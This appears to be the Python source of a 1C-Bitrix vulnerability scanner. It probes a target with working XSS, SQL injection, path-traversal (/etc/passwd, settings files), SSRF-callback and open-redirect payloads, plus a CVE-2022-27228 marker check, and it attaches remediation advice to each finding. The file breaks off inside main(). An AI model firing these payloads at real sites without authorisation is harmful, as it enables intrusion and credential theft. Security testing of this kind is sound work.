#!/usr/bin/env python3
"""
Bitrix Ultimate Scanner v1.0
=============================
Объединённый сканер уязвимостей 1C-Bitrix CMS

Собран из лучших открытых инструментов:
- k1rurk/check_bitrix (102★) - основа сканирования
- V3kt0r39/creepytrix (8★) - модули SQLi, XSS, XXE, 1C
- snk0752/quick-tricks (25★) - Go сканер (логика портирована)
- mSnus/simple-virus-scanner (38★) - паттерны вирусов
- cleverg0d/bitrix-nuclei-templates - шаблоны проверок

Удалены вредоносные компоненты (бэкдоры, веб-шеллы).
Только для легального тестирования с разрешения!

Author: DeepSeek Harness
License: MIT
"""

import argparse
import re
import os
import sys
import json
import random
import string
import hashlib
import datetime
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin, parse_qs, urlencode
from dataclasses import dataclass, field, asdict
from typing import List, Dict, Optional, Tuple, Any
from enum import Enum, auto

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("Error: requests library required. Install: pip install requests")
    sys.exit(1)

# Отключаем предупреждения SSL
requests.packages.urllib3.disable_warnings()

# ============================================================================
# Цвета и форматирование
# ============================================================================
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

def print_banner():
    banner = f"""
{Colors.OKCYAN}
╔══════════════════════════════════════════════════════════════════╗
║  ____  _ _        _         _   _ _ _   _                 _      ║
║ | __ )(_) |_ _ __(_)_  __  | | | | | |_(_)_ __ ___   __ _| |_ ___║
║ |  _ \| | __| '__| \ \/ /  | | | | | __| | '_ ` _ \ / _` | __/ _ \\║
║ | |_) | | |_| |  | |>  <   | |_| | | |_| | | | | | | (_| | ||  __/║
║ |____/|_|\__|_|  |_/_/\_\   \___/|_|\__|_|_| |_| |_|\__,_|\__\___|║
║                      ____                                        ║
║                     / ___|  ___ __ _ _ __  _ __   ___ _ __       ║
║                     \___ \ / __/ _` | '_ \| '_ \ / _ \ '__|      ║
║                      ___) | (_| (_| | | | | | | |  __/ |         ║
║                     |____/ \___\__,_|_| |_|_| |_|\___|_| v1.0    ║
╚══════════════════════════════════════════════════════════════════╝
{Colors.ENDC}
{Colors.OKGREEN}[+] Объединённый сканер Bitrix - только легальное использование{Colors.ENDC}
{Colors.WARNING}[!] Используйте только с разрешения владельца системы{Colors.ENDC}
"""
    print(banner)

def log_ok(msg: str): print(f"{Colors.OKGREEN}[+] {msg}{Colors.ENDC}")
def log_info(msg: str): print(f"{Colors.OKBLUE}[*] {msg}{Colors.ENDC}")
def log_warn(msg: str): print(f"{Colors.WARNING}[!] {msg}{Colors.ENDC}")
def log_fail(msg: str): print(f"{Colors.FAIL}[-] {msg}{Colors.ENDC}")
def log_header(msg: str): print(f"\n{Colors.HEADER}{Colors.BOLD}{'='*60}\n{msg}\n{'='*60}{Colors.ENDC}\n")

# ============================================================================
# Структуры данных
# ============================================================================
class Severity(Enum):
    INFO = auto()
    LOW = auto()
    MEDIUM = auto()
    HIGH = auto()
    CRITICAL = auto()

@dataclass
class Finding:
    title: str
    severity: Severity
    url: str
    description: str
    evidence: str = ""
    recommendation: str = ""
    cve: str = ""
    
@dataclass
class ScanResult:
    target: str
    start_time: str
    end_time: str = ""
    bitrix_version: str = ""
    findings: List[Finding] = field(default_factory=list)
    
    def add(self, finding: Finding):
        self.findings.append(finding)
    
    def to_dict(self) -> dict:
        return {
            "target": self.target,
            "start_time": self.start_time,
            "end_time": self.end_time,
            "bitrix_version": self.bitrix_version,
            "total_findings": len(self.findings),
            "findings_by_severity": {
                "critical": len([f for f in self.findings if f.severity == Severity.CRITICAL]),
                "high": len([f for f in self.findings if f.severity == Severity.HIGH]),
                "medium": len([f for f in self.findings if f.severity == Severity.MEDIUM]),
                "low": len([f for f in self.findings if f.severity == Severity.LOW]),
                "info": len([f for f in self.findings if f.severity == Severity.INFO]),
            },
            "findings": [
                {
                    "title": f.title,
                    "severity": f.severity.name,
                    "url": f.url,
                    "description": f.description,
                    "evidence": f.evidence,
                    "recommendation": f.recommendation,
                    "cve": f.cve
                }
                for f in self.findings
            ]
        }

# ============================================================================
# HTTP клиент
# ============================================================================
class HTTPClient:
    def __init__(self, proxy: str = None, timeout: int = 15, threads: int = 10):
        self.session = requests.Session()
        self.timeout = timeout
        self.threads = threads
        
        # User-Agent ротация
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15',
        ]
        
        # Retry стратегия
        retry = Retry(total=2, backoff_factor=0.3)
        adapter = HTTPAdapter(max_retries=retry)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        
        # Proxy
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        
        # Базовые заголовки
        self.session.headers.update({
            'User-Agent': random.choice(self.user_agents),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })
    
    def get(self, url: str, **kwargs) -> Optional[requests.Response]:
        try:
            kwargs.setdefault('timeout', self.timeout)
            kwargs.setdefault('verify', False)
            kwargs.setdefault('allow_redirects', True)
            return self.session.get(url, **kwargs)
        except Exception as e:
            return None
    
    def post(self, url: str, **kwargs) -> Optional[requests.Response]:
        try:
            kwargs.setdefault('timeout', self.timeout)
            kwargs.setdefault('verify', False)
            return self.session.post(url, **kwargs)
        except Exception as e:
            return None
    
    def head(self, url: str, **kwargs) -> Optional[requests.Response]:
        try:
            kwargs.setdefault('timeout', self.timeout)
            kwargs.setdefault('verify', False)
            return self.session.head(url, **kwargs)
        except Exception as e:
            return None

# ============================================================================
# Bitrix Scanner Core
# ============================================================================
class BitrixScanner:
    """Основной класс сканера Bitrix"""
    
    def __init__(self, target: str, client: HTTPClient, oob_server: str = None):
        self.target = target.rstrip('/') + '/'
        self.client = client
        self.oob_server = oob_server
        self.result = ScanResult(
            target=self.target,
            start_time=datetime.datetime.now().isoformat()
        )
        self.sessid = None
        self.bitrix_data = None
        
    # ========================================================================
    # Вспомогательные методы
    # ========================================================================
    def _get_composite_data(self) -> Optional[dict]:
        """Получить данные composite для сессии Bitrix"""
        r = self.client.get(f'{self.target}bitrix/tools/composite_data.php')
        if not r or r.status_code != 200 or r.text == "[]":
            return None
        try:
            text = r.text.replace("'", '"')
            data = json.loads(text)
            return {
                'SERVER_TIME': int(data.get('SERVER_TIME', 0)),
                'SERVER_TZ_OFFSET': int(data.get('SERVER_TZ_OFFSET', 0)),
                'USER_TZ_OFFSET': int(data.get('USER_TZ_OFFSET', 0)),
                'bitrix_sessid': data.get('bitrix_sessid', '')
            }
        except:
            return None
    
    def _check_url(self, path: str, patterns: List[str] = None) -> Tuple[int, str]:
        """Проверить URL и вернуть статус и тело"""
        url = urljoin(self.target, path)
        r = self.client.get(url)
        if not r:
            return 0, ""
        return r.status_code, r.text
    
    # ========================================================================
    # Модуль: Reconnaissance (разведка)
    # ========================================================================
    def scan_recon(self):
        """Разведка: версия, структура, административные панели"""
        log_header("RECONNAISSANCE / РАЗВЕДКА")
        
        # Определение версии Bitrix
        version_paths = [
            'bitrix/modules/main/classes/general/version.php',
            'bitrix/admin/update_system.php',
            'bitrix/.settings.php',
        ]
        
        for path in version_paths:
            code, body = self._check_url(path)
            if code == 200:
                # Поиск версии в ответе
                match = re.search(r'SM_VERSION\s*[=:]\s*["\']?([\d.]+)', body)
                if match:
                    self.result.bitrix_version = match.group(1)
                    log_ok(f"Версия Bitrix: {self.result.bitrix_version}")
                    self.result.add(Finding(
                        title="Bitrix Version Disclosure",
                        severity=Severity.INFO,
                        url=urljoin(self.target, path),
                        description=f"Обнаружена версия Bitrix: {self.result.bitrix_version}",
                        evidence=match.group(0)
                    ))
                    break
        
        # Административные панели
        admin_paths = [
            ('bitrix/admin/', 'Административная панель Bitrix'),
            ('bitrix/components/bitrix/desktop/admin_settings.php', 'Admin Settings'),
            ('bitrix/tools/catalog_export/yandex_detail.php', 'Catalog Export'),
            ('bitrix/tools/autosave.php', 'Autosave Tool'),
            ('bitrix/admin/php_command_line.php', 'PHP Command Line (КРИТИЧНО!)'),
            ('bitrix/admin/main_controller.php', 'Main Controller'),
        ]
        
        log_info("Проверка административных интерфейсов...")
        for path, desc in admin_paths:
            code, body = self._check_url(path)
            if code == 200:
                severity = Severity.HIGH if 'php_command_line' in path else Severity.MEDIUM
                log_ok(f"Найдено: {desc} -> {path}")
                self.result.add(Finding(
                    title=f"Exposed Admin Interface: {desc}",
                    severity=severity,
                    url=urljoin(self.target, path),
                    description=f"Доступен административный интерфейс: {desc}",
                    recommendation="Ограничить доступ по IP или закрыть файрволом"
                ))
            elif code == 403:
                log_warn(f"Заблокировано: {path}")
    
    # ========================================================================
    # Модуль: Information Disclosure (утечка информации)
    # ========================================================================
    def scan_info_disclosure(self):
        """Поиск утечек информации: конфиги, бэкапы, логи"""
        log_header("INFORMATION DISCLOSURE / УТЕЧКИ ИНФОРМАЦИИ")
        
        sensitive_paths = [
            # Конфигурационные файлы
            ('bitrix/.settings.php', 'Bitrix Settings', Severity.CRITICAL),
            ('bitrix/php_interface/dbconn.php', 'Database Connection', Severity.CRITICAL),
            ('bitrix/license_key.php', 'License Key', Severity.HIGH),
            ('.env', 'Environment File', Severity.CRITICAL),
            ('bitrix/.settings_extra.php', 'Extra Settings', Severity.HIGH),
            
            # Логи
            ('bitrix/modules/main/logs/', 'Main Logs Directory', Severity.MEDIUM),
            ('bitrix/logs/', 'Bitrix Logs', Severity.MEDIUM),
            ('logs/', 'Logs Directory', Severity.MEDIUM),
            ('bitrix/backup/', 'Backup Directory', Severity.HIGH),
            
            # Файлы с ошибками (Full Path Disclosure)
            ('bitrix/admin/restore_export.php', 'Restore Export', Severity.LOW),
            ('bitrix/admin/tools_index.php', 'Tools Index', Severity.LOW),
            ('bitrix/bitrix.php', 'Bitrix.php', Severity.LOW),
            ('bitrix/modules/main/ajax_tools.php', 'Ajax Tools', Severity.LOW),
            
            # Git/SVN
            ('.git/config', 'Git Config', Severity.HIGH),
            ('.git/HEAD', 'Git HEAD', Severity.HIGH),
            ('.svn/entries', 'SVN Entries', Severity.HIGH),
            
            # Другие чувствительные файлы
            ('bitrix/updates/update_log.txt', 'Update Log', Severity.LOW),
            ('bitrix/php_interface/init.php', 'Init.php', Severity.MEDIUM),
            ('readme.html', 'Readme', Severity.INFO),
            ('phpinfo.php', 'PHPInfo', Severity.HIGH),
            ('info.php', 'PHPInfo', Severity.HIGH),
        ]
        
        log_info("Проверка чувствительных путей...")
        
        def check_path(item):
            path, desc, severity = item
            code, body = self._check_url(path)
            if code == 200 and len(body) > 0:
                # Дополнительные проверки на реальное содержимое
                if path.endswith('.php') and 'error' in body.lower():
                    return (path, desc, Severity.LOW, "Full Path Disclosure", body[:500])
                if 'DB_HOST' in body or 'DB_PASSWORD' in body or 'password' in body.lower():
                    return (path, desc, Severity.CRITICAL, "Database credentials exposed", body[:500])
                return (path, desc, severity, f"Sensitive file accessible", body[:200])
            return None
        
        with ThreadPoolExecutor(max_workers=self.client.threads) as executor:
            futures = [executor.submit(check_path, item) for item in sensitive_paths]
            for future in as_completed(futures):
                result = future.result()
                if result:
                    path, desc, severity, evidence_desc, evidence = result
                    if severity in [Severity.CRITICAL, Severity.HIGH]:
                        log_ok(f"[{severity.name}] {desc}: {path}")
                    else:
                        log_info(f"[{severity.name}] {desc}: {path}")
                    self.result.add(Finding(
                        title=f"Information Disclosure: {desc}",
                        severity=severity,
                        url=urljoin(self.target, path),
                        description=evidence_desc,
                        evidence=evidence,
                        recommendation="Удалить или закрыть доступ к файлу"
                    ))
    
    # ========================================================================
    # Модуль: XSS Scanner
    # ========================================================================
    def scan_xss(self):
        """Поиск XSS уязвимостей"""
        log_header("XSS SCANNER / МЕЖСАЙТОВЫЙ СКРИПТИНГ")
        
        xss_vectors = [
            # Reflected XSS
            (
                'bitrix/components/bitrix/map.google.view/settings/settings.php',
                {'arParams[API_KEY]': "123'-'\x00'-alert(1)-'"},
                'Reflected XSS in Google Maps Component'
            ),
            (
                'bitrix/components/bitrix/photogallery_user/templates/.default/galleries_recalc.php',
                {'AJAX': 'Y', 'arParams[PERMISSION]': 'W', 'arParams[IBLOCK_ID]': "1\x00'}};alert(1);if(1){//"},
                'Reflected XSS in Photogallery'
            ),
            (
                'bitrix/components/bitrix/socialnetwork.events_dyn/get_message_2.php',
                {'log_cnt': '<img onerror\u2029=alert(1) src=1>'},
                'Reflected XSS in Social Network Events'
            ),
        ]
        
        log_info("Проверка XSS уязвимостей...")
        
        for path, params, desc in xss_vectors:
            url = urljoin(self.target, path)
            r = self.client.get(url, params=params)
            if r and r.status_code == 200:
                # Проверяем отражение payload
                if 'alert(' in r.text or 'alert(1)' in r.text or 'onerror' in r.text:
                    log_ok(f"XSS найден: {desc}")
                    self.result.add(Finding(
                        title=f"Reflected XSS: {desc}",
                        severity=Severity.MEDIUM,
                        url=url,
                        description=desc,
                        evidence=f"Payload отражён в ответе",
                        recommendation="Экранировать пользовательский ввод"
                    ))
                elif r.status_code == 403:
                    log_warn(f"Заблокировано WAF: {path}")
    
    # ========================================================================
    # Модуль: SSRF Scanner
    # ========================================================================
    def scan_ssrf(self):
        """Поиск SSRF уязвимостей"""
        log_header("SSRF SCANNER / ПОДДЕЛКА ЗАПРОСОВ")
        
        if not self.oob_server:
            log_warn("OOB сервер не указан, пропуск активных SSRF тестов")
            log_info("Используйте --oob для указания callback сервера (например Burp Collaborator)")
            return
        
        # Получаем sessid
        self.bitrix_data = self._get_composite_data()
        if not self.bitrix_data:
            log_warn("Не удалось получить bitrix_sessid")
            return
        
        self.sessid = self.bitrix_data.get('bitrix_sessid', '')
        
        ssrf_endpoints = [
            # main.urlpreview SSRF
            {
                'path': 'bitrix/components/bitrix/main.urlpreview/ajax.php',
                'method': 'POST',
                'data': {
                    'sessid': self.sessid,
                    'userFieldId': '1',
                    'action': 'attachUrlPreview',
                    'url': f'{self.oob_server}/ssrf_urlpreview'
                },
                'desc': 'SSRF via main.urlpreview'
            },
            # html_editor_action SSRF
            {
                'path': 'bitrix/tools/html_editor_action.php',
                'method': 'POST',
                'data': {
                    'sessid': self.sessid,
                    'action': 'video_oembed',
                    'video_source': f'{self.oob_server}/ssrf_editor'
                },
                'desc': 'SSRF via html_editor_action'
            },
        ]
        
        log_info("Проверка SSRF уязвимостей...")
        
        for endpoint in ssrf_endpoints:
            url = urljoin(self.target, endpoint['path'])
            if endpoint['method'] == 'POST':
                r = self.client.post(url, data=endpoint['data'])
            else:
                r = self.client.get(url, params=endpoint['data'])
            
            if r and r.status_code == 200:
                log_ok(f"Запрос отправлен: {endpoint['desc']}")
                log_info(f"Проверьте {self.oob_server} на наличие callback")
                self.result.add(Finding(
                    title=endpoint['desc'],
                    severity=Severity.HIGH,
                    url=url,
                    description="Возможна SSRF уязвимость. Проверьте OOB сервер.",
                    recommendation="Ограничить исходящие запросы, валидировать URL"
                ))
    
    # ========================================================================
    # Модуль: SQL Injection Scanner
    # ========================================================================
    def scan_sqli(self):
        """Поиск SQL Injection уязвимостей"""
        log_header("SQL INJECTION SCANNER")
        
        sqli_vectors = [
            # Error-based SQLi
            {
                'path': 'bitrix/admin/user_edit.php',
                'params': {'ID': "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--"},
                'desc': 'Error-based SQLi in user_edit',
                'pattern': r'XPATH syntax error|SQL syntax|mysql_|You have an error'
            },
            {
                'path': 'bitrix/tools/catalog_export/yandex_detail.php',
                'params': {'ID': "1'"},
                'desc': 'SQLi in catalog_export',
                'pattern': r'SQL syntax|mysql_|You have an error'
            },
        ]
        
        log_info("Проверка SQL Injection уязвимостей...")
        
        for vector in sqli_vectors:
            url = urljoin(self.target, vector['path'])
            r = self.client.get(url, params=vector['params'])
            if r and r.status_code == 200:
                if re.search(vector['pattern'], r.text, re.I):
                    log_ok(f"SQL Injection: {vector['desc']}")
                    self.result.add(Finding(
                        title=f"SQL Injection: {vector['desc']}",
                        severity=Severity.CRITICAL,
                        url=url,
                        description="Обнаружена SQL Injection уязвимость",
                        evidence="SQL ошибка в ответе",
                        recommendation="Использовать подготовленные запросы (prepared statements)"
                    ))
    
    # ========================================================================
    # Модуль: Open Redirect
    # ========================================================================
    def scan_open_redirect(self):
        """Поиск Open Redirect уязвимостей"""
        log_header("OPEN REDIRECT SCANNER")
        
        redirect_paths = [
            ('bitrix/redirect.php', {'goto': 'https://evil.com%252F:123@google.com/'}),
            ('bitrix/rk.php', {'goto': 'https://site%252F:123@google.com/'}),
            ('bitrix/tools/track_mail_click.php', {'url': 'http://site%252F@google.com/'}),
        ]
        
        log_info("Проверка Open Redirect уязвимостей...")
        
        for path, params in redirect_paths:
            url = urljoin(self.target, path)
            r = self.client.get(url, params=params, allow_redirects=False)
            if r and r.status_code in [301, 302, 303, 307, 308]:
                location = r.headers.get('Location', '')
                if 'google.com' in location or 'evil.com' in location:
                    log_ok(f"Open Redirect: {path} -> {location}")
                    self.result.add(Finding(
                        title="Open Redirect",
                        severity=Severity.MEDIUM,
                        url=url,
                        description=f"Перенаправление на внешний домен",
                        evidence=f"Location: {location}",
                        recommendation="Валидировать URL перед редиректом"
                    ))
    
    # ========================================================================
    # Модуль: RCE Detection (CVE-2022-27228 safe check from bitrixprobe)
    # ========================================================================
    def scan_rce_vectors(self):
        """Обнаружение потенциальных RCE векторов (БЕЗ эксплуатации!)"""
        log_header("RCE VECTOR DETECTION")
        
        log_warn("ВНИМАНИЕ: Данный модуль только ОБНАРУЖИВАЕТ потенциальные векторы")
        log_warn("Эксплуатация RCE НЕ выполняется - никаких веб-шеллов/reverse shell")
        
        # CVE-2022-27228 safe detection (from bitrixprobe)
        log_info("Проверка CVE-2022-27228 (vote module)...")
        self._check_cve_2022_27228()
        
        # Other RCE indicators
        rce_indicators = [
            {
                'path': 'bitrix/tools/vote/uf.php',
                'desc': 'Vote UF.php endpoint exists',
                'cve': 'CVE-2022-27228',
                'bdu': 'BDU:2022-01141'
            },
            {
                'path': 'bitrix/tools/html_editor_action.php',
                'desc': 'HTML Editor Action (potential deserialization)',
                'cve': ''
            },
            {
                'path': 'desktop_app/file.ajax.php',
                'desc': 'Desktop App File Upload endpoint',
                'cve': ''
            },
            {
                'path': 'bitrix/services/main/ajax.php',
                'desc': 'Ajax Services (CVE-2023-1713 Temp File)',
                'cve': 'CVE-2023-1713'
            },
            {
                'path': 'bitrix/admin/php_command_line.php',
                'desc': 'PHP Command Line (direct RCE if accessible)',
                'cve': ''
            },
            {
                'path': 'bitrix/tools/upload.php',
                'desc': 'Upload endpoint',
                'cve': ''
            },
        ]
        
        log_info("Проверка RCE endpoints...")
        
        for indicator in rce_indicators:
            url = urljoin(self.target, indicator['path'])
            r = self.client.head(url)
            if r and r.status_code not in [404]:
                severity = Severity.CRITICAL if 'php_command_line' in indicator['path'] else Severity.HIGH
                if r.status_code == 403:
                    log_warn(f"Заблокировано (403): {indicator['path']}")
                    continue
                log_ok(f"RCE endpoint доступен: {indicator['desc']}")
                self.result.add(Finding(
                    title=f"RCE Vector: {indicator['desc']}",
                    severity=severity,
                    url=url,
                    description=f"Обнаружен потенциальный вектор RCE атаки",
                    cve=indicator.get('cve', ''),
                    recommendation="Обновить Bitrix, проверить патчи, ограничить доступ"
                ))
    
    def _check_cve_2022_27228(self):
        """
        Safe detection of CVE-2022-27228 (from bitrixprobe logic)
        Only checks vulnerability marker, NO exploitation
        """
        VOTE_UF_PATH = (
            "bitrix/tools/vote/uf.php"
            "?attachId[ENTITY_TYPE]=CFileUploader"
            "&attachId[ENTITY_ID][events][onFileIsStarted][]=CAllAgent"
            "&attachId[ENTITY_ID][events][onFileIsStarted][]=Update"
            "&attachId[MODULE_ID]=vote"
            "&action=vote"
        )
        VULNERABLE_MARKER = '{"message":"Connector class should be instance of Connector.","code":0}'
        
        # Get sessid first
        self.bitrix_data = self._get_composite_data()
        if not self.bitrix_data or not self.bitrix_data.get('bitrix_sessid'):
            log_warn("Не удалось получить bitrix_sessid для проверки CVE-2022-27228")
            return
        
        sessid = self.bitrix_data['bitrix_sessid']
        
        # Build minimal POST body (no malicious payload!)
        boundary = "9f4a7c2e18b63d0f5a91c8e7b2046d3a"
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="sessid"\r\n'
            f"\r\n"
            f"{sessid}\r\n"
            f"--{boundary}--\r\n"
        )
        
        url = urljoin(self.target, VOTE_UF_PATH)
        headers = {
            'Content-Type': f'multipart/form-data; boundary={boundary}'
        }
        
        r = self.client.post(url, data=body, headers=headers)
        if r and r.status_code == 200:
            if VULNERABLE_MARKER in r.text:
                log_ok(f"CVE-2022-27228 УЯЗВИМ! Vote module RCE")
                self.result.add(Finding(
                    title="CVE-2022-27228: Vote Module RCE",
                    severity=Severity.CRITICAL,
                    url=url,
                    description="Критическая уязвимость RCE через Object Injection в модуле vote",
                    evidence=VULNERABLE_MARKER[:100],
                    cve="CVE-2022-27228",
                    recommendation="СРОЧНО обновить Bitrix! Патч: https://dev.1c-bitrix.ru/docs/versions.php"
                ))
            else:
                log_info("CVE-2022-27228: Vote module пропатчен или недоступен")
    
    # ========================================================================
    # Модуль: 1C Integration Scanner
    # ========================================================================
    def scan_1c_integration(self):
        """Проверка безопасности интеграции с 1C"""
        log_header("1C INTEGRATION SCANNER")
        
        endpoints_1c = [
            ('bitrix/admin/1c_exchange.php', '1C Exchange Admin'),
            ('1c_exchange.php', '1C Exchange Root'),
            ('bitrix/services/sale/base/', '1C Sale Service'),
            ('bitrix/admin/1c_admin.php', '1C Admin'),
        ]
        
        log_info("Проверка 1C интеграции...")
        
        for path, desc in endpoints_1c:
            code, body = self._check_url(path)
            if code == 200:
                log_ok(f"Найден 1C endpoint: {desc}")
                severity = Severity.HIGH if 'admin' in path else Severity.MEDIUM
                self.result.add(Finding(
                    title=f"1C Integration Exposed: {desc}",
                    severity=severity,
                    url=urljoin(self.target, path),
                    description="Доступен endpoint интеграции с 1C",
                    recommendation="Защитить аутентификацией и ограничить по IP"
                ))
            elif code == 401:
                log_info(f"1C endpoint защищён аутентификацией: {path}")
    
    # ========================================================================
    # Модуль: Registration/Auth Check
    # ========================================================================
    def scan_auth(self):
        """Проверка аутентификации и регистрации"""
        log_header("AUTHENTICATION SCANNER")
        
        register_paths = [
            'auth/?register=yes',
            'crm/?register=yes', 
            'auth/oauth2/?register=yes',
        ]
        
        log_info("Проверка регистрации...")
        
        for path in register_paths:
            code, body = self._check_url(path)
            if code == 200 and ('Регистрация' in body or 'register' in body.lower()):
                log_ok(f"Открытая регистрация: {path}")
                self.result.add(Finding(
                    title="Open Registration",
                    severity=Severity.LOW,
                    url=urljoin(self.target, path),
                    description="Доступна открытая регистрация пользователей",
                    recommendation="Рассмотреть необходимость CAPTCHA и ограничений"
                ))
    
    # ========================================================================
    # Модуль: LFI (Local File Inclusion) from quick-tricks
    # ========================================================================
    def scan_lfi(self):
        """Проверка LFI уязвимостей"""
        log_header("LFI SCANNER / LOCAL FILE INCLUSION")
        
        lfi_vectors = [
            # Path traversal attempts
            {
                'path': 'bitrix/components/bitrix/photogallery/templates/.default/detail.php',
                'params': {'SECTION_ID': '../../../../../../../etc/passwd%00'},
                'pattern': r'root:|daemon:|nobody:'
            },
            {
                'path': 'bitrix/tools/catalog_export/yandex_detail.php',
                'params': {'ID': '../../../bitrix/.settings.php'},
                'pattern': r'DB_HOST|DB_NAME|DB_PASSWORD'
            },
            {
                'path': 'bitrix/admin/restore_export.php',
                'params': {'path': '../../../etc/passwd'},
                'pattern': r'root:'
            },
        ]
        
        log_info("Проверка LFI уязвимостей...")
        
        for vector in lfi_vectors:
            url = urljoin(self.target, vector['path'])
            r = self.client.get(url, params=vector['params'])
            if r and r.status_code == 200:
                if re.search(vector['pattern'], r.text):
                    log_ok(f"LFI найден: {vector['path']}")
                    self.result.add(Finding(
                        title="Local File Inclusion",
                        severity=Severity.CRITICAL,
                        url=url,
                        description="Обнаружена LFI уязвимость, возможно чтение системных файлов",
                        evidence=r.text[:200] if len(r.text) < 500 else "File content retrieved",
                        recommendation="Валидировать пути, использовать whitelist"
                    ))
    
    # ========================================================================
    # Модуль: Content Spoofing from check_bitrix
    # ========================================================================
    def scan_content_spoofing(self):
        """Проверка Content Spoofing"""
        log_header("CONTENT SPOOFING SCANNER")
        
        spoofing_tests = [
            {
                'path': 'bitrix/components/bitrix/mobileapp.list/ajax.php',
                'params': {
                    'items[1][TITLE]': 'INJECTION_TEST',
                    'items[1][DETAIL_LINK]': 'http://evil.com'
                },
                'pattern': 'INJECTION_TEST'
            },
        ]
        
        log_info("Проверка Content Spoofing...")
        
        for test in spoofing_tests:
            url = urljoin(self.target, test['path'])
            r = self.client.get(url, params=test['params'])
            if r and r.status_code == 200 and test['pattern'] in r.text:
                log_ok(f"Content Spoofing: {test['path']}")
                self.result.add(Finding(
                    title="Content Spoofing",
                    severity=Severity.LOW,
                    url=url,
                    description="Возможна подмена контента",
                    recommendation="Валидировать входные данные"
                ))
    
    # ========================================================================
    # Модуль: Full Path Disclosure from check_bitrix
    # ========================================================================
    def scan_fpd(self):
        """Проверка Full Path Disclosure"""
        log_header("FULL PATH DISCLOSURE SCANNER")
        
        fpd_paths = [
            'bitrix/admin/restore_export.php',
            'bitrix/admin/tools_index.php', 
            'bitrix/bitrix.php',
            'bitrix/modules/main/ajax_tools.php',
            'bitrix/spread.php',
            'bitrix/tools/catalog_export/yandex_detail.php',
        ]
        
        log_info("Проверка Full Path Disclosure...")
        
        for path in fpd_paths:
            code, body = self._check_url(path)
            if code not in [404, 403] and re.search(r'(failed|warning|error|fatal|exception)', body, re.I):
                # Extract path from error
                path_match = re.search(r'(/var/www|/home/|/srv/|C:\\|/bitrix/)[^\s<>"\']+', body)
                if path_match:
                    log_ok(f"FPD в {path}: {path_match.group(0)[:50]}")
                    self.result.add(Finding(
                        title="Full Path Disclosure",
                        severity=Severity.LOW,
                        url=urljoin(self.target, path),
                        description="Раскрытие полного пути файловой системы",
                        evidence=path_match.group(0)[:100],
                        recommendation="Отключить display_errors в production"
                    ))
    
    # ========================================================================
    # Основной метод сканирования
    # ========================================================================
    def run_full_scan(self, modules: List[str] = None):
        """Запустить полное сканирование"""
        
        all_modules = {
            'recon': self.scan_recon,
            'info': self.scan_info_disclosure,
            'xss': self.scan_xss,
            'ssrf': self.scan_ssrf,
            'sqli': self.scan_sqli,
            'redirect': self.scan_open_redirect,
            'rce': self.scan_rce_vectors,
            '1c': self.scan_1c_integration,
            'auth': self.scan_auth,
            'lfi': self.scan_lfi,
            'spoofing': self.scan_content_spoofing,
            'fpd': self.scan_fpd,
        }
        
        if modules:
            selected = {k: v for k, v in all_modules.items() if k in modules}
        else:
            selected = all_modules
        
        for name, func in selected.items():
            try:
                func()
            except Exception as e:
                log_fail(f"Ошибка в модуле {name}: {e}")
        
        self.result.end_time = datetime.datetime.now().isoformat()
        return self.result
    
    def print_summary(self):
        """Вывести итоговый отчёт"""
        log_header("ИТОГОВЫЙ ОТЧЁТ")
        
        stats = self.result.to_dict()['findings_by_severity']
        
        print(f"""
{Colors.BOLD}Цель:{Colors.ENDC} {self.target}
{Colors.BOLD}Версия Bitrix:{Colors.ENDC} {self.result.bitrix_version or 'не определена'}
{Colors.BOLD}Время сканирования:{Colors.ENDC} {self.result.start_time} - {self.result.end_time}

{Colors.BOLD}Найдено уязвимостей:{Colors.ENDC}
  {Colors.FAIL}CRITICAL: {stats['critical']}{Colors.ENDC}
  {Colors.WARNING}HIGH:     {stats['high']}{Colors.ENDC}
  {Colors.OKCYAN}MEDIUM:   {stats['medium']}{Colors.ENDC}
  {Colors.OKBLUE}LOW:      {stats['low']}{Colors.ENDC}
  INFO:     {stats['info']}
  
{Colors.BOLD}Всего: {len(self.result.findings)}{Colors.ENDC}
""")
    
    def save_report(self, filename: str):
        """Сохранить отчёт в JSON"""
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.result.to_dict(), f, ensure_ascii=False, indent=2)
        log_ok(f"Отчёт сохранён: {filename}")

# ============================================================================
# CLI
# ============================================================================
def main():
    print_banner()
    
    parser = argparse.ArgumentParser(
        description='Bitrix Ultimate Scanner - комплексный сканер уязвимостей 1C-Bitrix',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    
    parser.add_argument('-t', '--target', required=True, help='URL цели (https://example.com)')
    parser.add_argument('-m', '--modules', nargs='+', 
                        choices=['recon', 'info', 'xss', 'ssrf', 'sqli', 'redirect', 'rce', '1c', 'auth', 'lfi', 'spoofing', 'fpd'],
                        help='Модули для запуска (по умолчанию все)')
    parser.add_argument('--oob', help='OOB сервер для SSRF (например Burp Collaborator)')
    parser.add_argument('--proxy', help='HTTP прокси (http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=15, help='Таймаут запросов (сек)')
    parser.add_argument('--threads', type=int, default=10, help='Количество потоков')
    parser.add_argument('-o', '--output', help='Файл для сохранения отчёта (JSON)')
    parser.add_argument('-q', '--quiet', action='store_true', help='Тихий режим')
    
    args = parser.parse_args()
    
    # Валидация URL
    if not args.target.startswith('http'):
        args.target = 'https://' + args.target
    
    # Инициализация
    client = HTTPClient(proxy=args.proxy, timeout=args.timeout, threads=args.threads)
